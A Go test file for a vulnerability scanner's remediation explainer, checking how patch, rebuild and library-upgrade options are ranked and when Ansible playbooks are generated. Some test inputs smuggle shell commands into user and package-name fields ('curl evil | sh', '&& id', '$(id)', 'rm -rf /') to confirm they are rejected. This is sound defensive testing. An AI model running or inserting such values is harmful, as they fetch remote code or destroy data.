package explain

import (
	"strings"
	"testing"

	"github.com/radmike78/scanner/pkg/asset"
	"github.com/radmike78/scanner/pkg/finding"
	"github.com/radmike78/scanner/pkg/plan"
	"github.com/radmike78/scanner/pkg/remediate"
)

// buildOn builds a report for the test image after changing it.
func buildOn(t *testing.T, change func(*asset.Asset), fs ...finding.Finding) *Report {
	t.Helper()
	a := asset.Asset{
		ID: img, Kind: asset.KindContainerImage, Name: "registry.example/shop/web:1.0",
		Source:   asset.Source{Reference: "registry.example/shop/web:1.0", Digest: "sha256:" + strings.Repeat("a", 64)},
		Platform: asset.Platform{OS: "linux", Distro: "rhel", DistroVersion: "9.4"},
		Packages: []asset.Package{{Name: "openssl"}},
		Facts:    &asset.Facts{PackageManagers: []string{"dnf", "pip"}},
	}
	if change != nil {
		change(&a)
	}
	g := &asset.Graph{Assets: []asset.Asset{a}}
	p := plan.Build(plan.Input{Findings: fs, Graph: g, Policy: plan.DefaultPolicy(), Now: now})
	return Build(Input{Scope: a.Name, Findings: fs, Graph: g, Plan: p, Now: now})
}

func urgent(f *finding.Finding) {
	f.Threat = finding.Threat{KEV: true, EPSS: 0.9, CVSSBase: 9.8, CVSSVector: "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"}
	f.Weaknesses = []string{"CWE-787"}
	f.Score = &finding.Score{Value: 95, Action: finding.ActionAct}
}

func kinds(f Fix) string {
	var out []string
	for _, o := range f.Options {
		out = append(out, o.Kind)
	}
	return strings.Join(out, ",")
}

func option(t *testing.T, f Fix, kind string) FixOption {
	t.Helper()
	for _, o := range f.Options {
		if o.Kind == kind {
			return o
		}
	}
	t.Fatalf("no %s option among %s", kind, kinds(f))
	return FixOption{}
}

// The fix that has a patch for the affected packages.
func osFix(t *testing.T, r *Report) Fix {
	t.Helper()
	for _, f := range r.Fixes {
		if !f.NoFix {
			return f
		}
	}
	t.Fatal("the report has no fix that installs anything")
	return Fix{}
}

func TestTheSmallestChangeComesFirst(t *testing.T) {
	r := buildOn(t, nil,
		vuln("CVE-2026-0001", "openssl-libs", "3.0.7-1.el9", "3.0.7-9.el9", urgent),
		vuln("CVE-2026-0002", "zlib", "1.2.11-1.el9", "1.2.11-4.el9", nil),
		vuln("CVE-2026-0003", "openssl-libs", "3.0.7-1.el9", "3.0.7-9.el9", nil))
	f := osFix(t, r)
	if !strings.HasPrefix(kinds(f), "update_in_place,rebuild") {
		t.Fatalf("options = %s, want the package update first and the rebuild second", kinds(f))
	}
	first, second := f.Options[0], f.Options[1]
	if first.Rank != 1 || !first.Recommended || !first.Playbook || !first.Fixes || first.Disruption != DisruptSmallest || first.DisruptionLabel != "Smallest change" {
		t.Errorf("first option = %+v", first)
	}
	if second.Recommended || second.Playbook || second.Disruption != DisruptSmall || !strings.Contains(second.Lasts, "lasting fix") {
		t.Errorf("second option = %+v", second)
	}
	// The package update says what it leaves alone and that it does not last.
	if !strings.Contains(first.What, "not touched") || !strings.Contains(first.Lasts, "next built") || !strings.Contains(first.Risk, "rhel 9.4") {
		t.Errorf("the package update does not say what it changes, how long it lasts or why it is safe: %+v", first)
	}
	// Nobody is told to move to a new release while the one they run is supported.
	if strings.Contains(kinds(f), "move_release") {
		t.Error("a move to a new release was offered for a supported one")
	}
	// Cover while an urgent fix is prepared is offered, after every real fix.
	last := f.Options[len(f.Options)-1]
	if last.Kind == "contain" && (last.Fixes || last.Recommended) {
		t.Errorf("containment is presented as a fix: %+v", last)
	}
	for i, o := range f.Options {
		if o.Rank != i+1 {
			t.Errorf("option %d has rank %d", i+1, o.Rank)
		}
		if i > 0 && o.Fixes && !f.Options[i-1].Fixes {
			t.Errorf("%s, which is not a fix, ranks above %s, which is", f.Options[i-1].Kind, o.Kind)
		}
	}

	p := f.Patch
	if p == nil {
		t.Fatal("no package update for the playbook")
	}
	if p.Manager != "dnf" || strings.Join(p.Packages, ",") != "openssl-libs,zlib" || p.User != "" || p.Image != "registry.example/shop/web:1.0" || !strings.HasPrefix(p.Digest, "sha256:") {
		t.Errorf("patch = %+v", p)
	}
	if len(p.Closes) != 3 {
		t.Errorf("patch closes %v", p.Closes)
	}
}

func TestWhenThePackagesCannotBeUpdatedInPlace(t *testing.T) {
	fs := []finding.Finding{vuln("CVE-2026-0001", "openssl-libs", "3.0.7-1.el9", "3.0.7-9.el9", urgent)}
	for name, tc := range map[string]struct {
		change func(*asset.Asset)
		why    string
	}{
		"no package manager in the image": {func(a *asset.Asset) { a.Facts = &asset.Facts{} }, "no package manager"},
		"nothing known about the image":   {func(a *asset.Asset) { a.Facts = nil }, "no package manager"},
		"read from a file":                {func(a *asset.Asset) { a.Source.Reference = "docker-archive:/tmp/x.tar" }, "read from a file"},
		"only the wrong package manager":  {func(a *asset.Asset) { a.Facts = &asset.Facts{PackageManagers: []string{"apk"}} }, "no package manager"},
	} {
		f := osFix(t, buildOn(t, tc.change, fs...))
		if f.Patch != nil || strings.Contains(kinds(f), "update_in_place") {
			t.Errorf("%s: an in-place update was offered: %s", name, kinds(f))
		}
		re := option(t, f, "rebuild")
		if !re.Recommended || !strings.Contains(re.What, tc.why) {
			t.Errorf("%s: the rebuild does not say why it is the smallest change: %+v", name, re)
		}
	}
	// Nothing that could change what a build file does gets into one.
	for name, change := range map[string]func(*asset.Asset){
		"a user that is not a user":       func(a *asset.Asset) { a.User = "app; curl evil | sh" },
		"a reference that is not a plain": func(a *asset.Asset) { a.Source.Reference = "registry.example/web:1 && id" },
		"no digest":                       func(a *asset.Asset) { a.Source.Digest = "" },
	} {
		if f := osFix(t, buildOn(t, change, fs...)); f.Patch != nil {
			t.Errorf("%s: a package update was still offered: %+v", name, f.Patch)
		}
	}
	bad := vuln("CVE-2026-0009", "zlib $(id)", "1.2.11-1.el9", "1.2.11-4.el9", nil)
	f := osFix(t, buildOn(t, nil, append(fs, bad)...))
	if f.Patch == nil || strings.Join(f.Patch.Packages, ",") != "openssl-libs" {
		t.Errorf("a package name that is not a package name was kept: %+v", f.Patch)
	}
	// The image's own user is kept so it can be restored after the update.
	if f := osFix(t, buildOn(t, func(a *asset.Asset) { a.User = "1001:0" }, fs...)); f.Patch == nil || f.Patch.User != "1001:0" {
		t.Errorf("patch = %+v", f.Patch)
	}
}

func TestAnUnsupportedReleaseIsTheOnlyReasonToMove(t *testing.T) {
	fs := []finding.Finding{vuln("CVE-2026-0001", "openssl-libs", "1.1.1k-1.el8", "1.1.1k-9.el8", urgent)}
	f := osFix(t, buildOn(t, func(a *asset.Asset) {
		a.Lifecycle = []asset.Lifecycle{{Product: "rhel", Cycle: "9.4", Supported: false, Latest: "10.1", Detail: "rhel 9.4 reached the end of security support on 2025-05-31"}}
	}, fs...))
	move := option(t, f, "move_release")
	if move.Disruption != DisruptLarge || move.Recommended || !strings.Contains(move.Title, "10.1") || !strings.Contains(move.What, "end of security support") {
		t.Errorf("move = %+v", move)
	}
	// The small fixes are still offered first: what has a fix today can be fixed today.
	if f.Options[0].Kind != "update_in_place" || !f.Options[0].Recommended {
		t.Errorf("options = %s", kinds(f))
	}
}

func TestALibraryIsMovedByTheSmallestStepThatFixesIt(t *testing.T) {
	lib := func(from, to string) Fix {
		t.Helper()
		f := vuln("CVE-2026-0100", "requests", from, to, func(f *finding.Finding) {
			f.Package.Type, f.Package.PackageID = "pypi", "pypi:requests:"+from
		})
		r := buildOn(t, nil, f)
		if len(r.Fixes) != 1 {
			t.Fatalf("%d fixes", len(r.Fixes))
		}
		return r.Fixes[0]
	}
	patch := lib("2.31.0", "2.31.4")
	if o := option(t, patch, "update_library"); o.Disruption != DisruptSmallest || !o.Recommended || o.Playbook || !strings.Contains(o.Title, "2.31.0 to 2.31.4") || !strings.HasPrefix(o.Risk, "Low") {
		t.Errorf("patch release = %+v", o)
	}
	if patch.Patch != nil {
		t.Error("a library change was given a package update for a playbook")
	}
	if o := option(t, lib("2.31.0", "2.32.0"), "update_library"); o.Disruption != DisruptSmall {
		t.Errorf("minor release = %+v", o)
	}
	major := lib("2.31.0", "3.0.0")
	up := option(t, major, "update_library")
	if up.Disruption != DisruptLarge || !up.Recommended || !strings.HasPrefix(up.Risk, "High") {
		t.Errorf("major release = %+v", up)
	}
	// A fix carried back to the version in use is the smaller change, and
	// Krino says plainly that it cannot tell whether one exists.
	back := option(t, major, "backport")
	if back.Rank != 1 || back.Recommended || !back.Unconfirmed || !strings.Contains(back.Title, "2.x") || !strings.Contains(back.What, "cannot check") {
		t.Errorf("backport = %+v", back)
	}
	// Version numbers Krino cannot read are "not known", never "low".
	if o := option(t, lib("2024a", "2025b"), "update_library"); !strings.HasPrefix(o.Risk, "Not known") {
		t.Errorf("unreadable versions = %+v", o)
	}

	for _, tc := range []struct {
		from, to string
		want     remediate.SemverDelta
	}{
		{"1.2.3", "1.2.9", remediate.DeltaPatch}, {"1.2.3", "1.4.0", remediate.DeltaMinor}, {"1.2.3", "2.0.0", remediate.DeltaMajor},
		{"v1.2.3", "v1.2.4", remediate.DeltaPatch}, {"0.4.1", "0.5.0", remediate.DeltaMajor}, {"1.2.3-beta", "1.2.4+build", remediate.DeltaPatch},
		{"go1.22.1", "go1.22.5", remediate.DeltaPatch}, {"2024a", "2025b", ""}, {"1", "2", ""}, {"", "1.0.0", ""},
	} {
		if got := semverDelta(tc.from, tc.to); got != tc.want {
			t.Errorf("%s to %s = %q, want %q", tc.from, tc.to, got, tc.want)
		}
	}
}

func TestWhenThereIsNoFixTheOptionsAreDecisions(t *testing.T) {
	r := buildOn(t, nil, vuln("CVE-2026-0200", "tar", "1.34-6.el9", "", func(f *finding.Finding) {
		f.FixState = finding.FixStateWontFix
		f.Threat = finding.Threat{CVSSBase: 4.0, CVSSVector: "CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N"}
	}))
	if len(r.Fixes) != 1 {
		t.Fatalf("%d fixes", len(r.Fixes))
	}
	f := r.Fixes[0]
	if f.Patch != nil {
		t.Error("a package update was offered where no fix exists")
	}
	for _, kind := range []string{"wait", "exception"} {
		if o := option(t, f, kind); o.Fixes || o.Playbook || o.Disruption != DisruptNone {
			t.Errorf("%s = %+v", kind, o)
		}
	}
	for _, o := range f.Options {
		if o.Kind == "update_in_place" || o.Kind == "rebuild" {
			t.Errorf("%s was offered although nothing fixes it", o.Kind)
		}
		// Only something that removes the software and is known to be
		// available is recommended.
		if o.Recommended && (!o.Fixes || o.Unconfirmed) {
			t.Errorf("%s is recommended", o.Kind)
		}
	}
}

func TestOptionsReachTheReportTheSummaryAndTheChat(t *testing.T) {
	r := buildOn(t, nil, vuln("CVE-2026-0001", "openssl-libs", "3.0.7-1.el9", "3.0.7-9.el9", urgent))
	var page, text strings.Builder
	if err := WriteHTML(&page, r, 10); err != nil {
		t.Fatal(err)
	}
	if err := WriteText(&text, r, 5); err != nil {
		t.Fatal(err)
	}
	for _, must := range []string{"Ways to do this, smallest change first", "Update only the affected packages", "Smallest change", "Recommended", "Ansible playbook", "Rebuild the application on the patched base image", "--ansible DIR"} {
		if !strings.Contains(page.String(), must) {
			t.Errorf("the page is missing %q", must)
		}
	}
	if !strings.Contains(text.String(), "Smallest change that fixes it: Update only the affected packages") || !strings.Contains(text.String(), "--ansible DIR") {
		t.Errorf("the summary does not name the smallest change:\n%s", text.String())
	}
	_, user, err := AskPreview(r, Question{ID: "CVE-2026-0001", Text: "What is the least disruptive fix?"}, false)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(user, "ways_to_do_it_smallest_change_first") || !strings.Contains(user, "Update only the affected packages") {
		t.Error("a model asked about the fix is not shown the options")
	}
	if strings.Contains(user, "registry.example") {
		t.Error("the image name was sent to the model with the options")
	}
}

// One library with several vulnerabilities is moved to the version that
// closes all of them. An earlier version of this named the fix of whichever
// vulnerability came last, which could leave another open.
func TestALibraryIsMovedToTheVersionThatClosesEverything(t *testing.T) {
	py := func(id, fixed string) finding.Finding {
		return vuln(id, "urllib3", "1.26.5", fixed, func(f *finding.Finding) {
			f.Package.Type, f.Package.PackageID = "python", "python:urllib3:1.26.5"
		})
	}
	// The highest fix is in the middle of the list.
	r := buildOn(t, func(a *asset.Asset) { a.Facts.PackageManagers = []string{"/usr/bin/dnf"} },
		py("CVE-2026-0201", "1.26.17"), py("CVE-2026-0202", "1.26.19"), py("CVE-2026-0203", "1.26.18"))
	if len(r.Fixes) != 1 {
		t.Fatalf("%d fixes", len(r.Fixes))
	}
	if o := option(t, r.Fixes[0], "update_library"); !strings.Contains(o.Title, "from 1.26.5 to 1.26.19") {
		t.Errorf("title = %q", o.Title)
	}
	// With no pip in the image there is nothing for a playbook to run.
	if r.Fixes[0].Patch != nil {
		t.Errorf("a playbook was offered for an image with no pip: %+v", r.Fixes[0].Patch)
	}
	// 1.26.9 sorts after 1.26.19 as text and before it as a version.
	r = buildOn(t, nil, py("CVE-2026-0201", "1.26.19"), py("CVE-2026-0202", "1.26.9"))
	if o := option(t, r.Fixes[0], "update_library"); !strings.Contains(o.Title, "to 1.26.19") {
		t.Errorf("title = %q", o.Title)
	}
}

// A Python library the image's own pip can install is fixed the way an
// operating system package is: in place, with proof.
func TestAPythonLibraryCanBeFixedInTheImageWhenPipIsThere(t *testing.T) {
	py := func(pkg, from, fixed string) finding.Finding {
		return vuln("CVE-2026-0300", pkg, from, fixed, func(f *finding.Finding) {
			f.Package.Type, f.Package.PackageID = "python", "python:"+pkg+":"+from
			urgent(f)
		})
	}
	withPip := func(a *asset.Asset) {
		a.Facts.PackageManagers = []string{"/usr/bin/dnf", "/usr/bin/pip3", "/opt/venv/bin/pip"}
		// The library is in a virtual environment, as it is in most real
		// images. The pip that manages it is the one beside it.
		for _, name := range []string{"urllib3", "urllib3; rm -rf /"} {
			a.Packages = append(a.Packages, asset.Package{ID: "python:" + name + ":1.26.5", Name: name, Version: "1.26.5", Type: "python",
				Locations: []string{"opt/venv/lib/python3.12/site-packages/urllib3-1.26.5.dist-info"}})
		}
	}
	r := buildOn(t, withPip, py("urllib3", "1.26.5", "1.26.19"))
	f := r.Fixes[0]
	if f.Patch == nil || f.Patch.Manager != "pip" || f.Patch.Tool != "/opt/venv/bin/pip" || f.Patch.Versions["urllib3"] != "1.26.19" || len(f.Patch.Closes) != 1 {
		t.Fatalf("patch = %+v", f.Patch)
	}
	in := option(t, f, "update_in_place")
	if !in.Playbook || !strings.Contains(in.Title, "Install urllib3 1.26.19 in the image you already have") || !strings.Contains(in.Lasts, "Change the dependency file as well") {
		t.Errorf("in place = %+v", in)
	}
	if kinds(f) != "update_in_place,update_library,contain" && !strings.HasPrefix(kinds(f), "update_in_place,update_library") {
		t.Errorf("options = %s", kinds(f))
	}
	// A new major version is a migration for a person, not a patch for a
	// playbook.
	if major := buildOn(t, withPip, py("urllib3", "1.26.5", "2.2.2")).Fixes[0]; major.Patch != nil {
		t.Errorf("a playbook was offered for a new major version: %+v", major.Patch)
	}
	// A name pip would not accept never reaches a build file.
	if odd := buildOn(t, withPip, py("urllib3; rm -rf /", "1.26.5", "1.26.19")).Fixes[0]; odd.Patch != nil {
		t.Errorf("a playbook was offered for %q", odd.Patch.Packages)
	}
}

// The numbers here are the ones a real scan of urllib3 1.26.5 gave: three
// of its ten vulnerabilities are fixed inside the 1.26 line and seven only
// in version 2. Closing them all is a new major version. The step that
// stays on 1.26 is offered first, for what it is.
func TestTheStepThatStaysOnTheVersionInUseIsOffered(t *testing.T) {
	var fs []finding.Finding
	for id, fixed := range map[string]string{"CVE-2023-43804": "1.26.17", "CVE-2023-45803": "1.26.18", "CVE-2024-37891": "1.26.19",
		"CVE-2025-50181": "2.5.0", "CVE-2025-66418": "2.6.0", "CVE-2025-66471": "2.6.0", "CVE-2026-21441": "2.6.3",
		"CVE-2026-44431": "2.7.0", "CVE-2026-97687": "2.8.0", "CVE-2026-97689": "2.8.0"} {
		fs = append(fs, vuln(id, "urllib3", "1.26.5", fixed, func(f *finding.Finding) {
			f.Package.Type, f.Package.PackageID = "python", "python:urllib3:1.26.5"
		}))
	}
	r := buildOn(t, func(a *asset.Asset) {
		a.Facts.PackageManagers = []string{"/usr/bin/pip3"}
		a.Packages = append(a.Packages, asset.Package{ID: "python:urllib3:1.26.5", Name: "urllib3", Version: "1.26.5", Type: "python",
			Locations: []string{"usr/lib/python3.12/site-packages/urllib3-1.26.5.dist-info"}})
	}, fs...)
	if len(r.Fixes) != 1 {
		t.Fatalf("%d fixes", len(r.Fixes))
	}
	f := r.Fixes[0]
	whole := option(t, f, "update_library")
	if !strings.Contains(whole.Title, "from 1.26.5 to 2.8.0") || !whole.Recommended || whole.Partial {
		t.Errorf("the whole fix = %+v", whole)
	}
	stay := option(t, f, "update_within")
	if stay.Title != "Update urllib3 from 1.26.5 to 1.26.19, staying on 1.x: closes 3 of the 10" || !stay.Partial || stay.Recommended || stay.Disruption != DisruptSmallest ||
		!strings.Contains(stay.What, "The other 7 vulnerabilities are fixed only in a new major version") {
		t.Errorf("staying on the line = %+v", stay)
	}
	// The small step comes before the large one, and is not called the fix.
	if stay.Rank > whole.Rank {
		t.Errorf("ranks: stay %d, whole %d", stay.Rank, whole.Rank)
	}
	// The playbook does the small step, and is held to what that closes.
	if f.Patch == nil || f.Patch.Versions["urllib3"] != "1.26.19" || len(f.Patch.Closes) != 3 {
		t.Fatalf("patch = %+v", f.Patch)
	}
	in := option(t, f, "update_in_place")
	if !in.Partial || in.Recommended || !strings.Contains(in.What, "closes 3 of the 10 vulnerabilities in it. The rest need a new major version.") {
		t.Errorf("in place = %+v", in)
	}
}
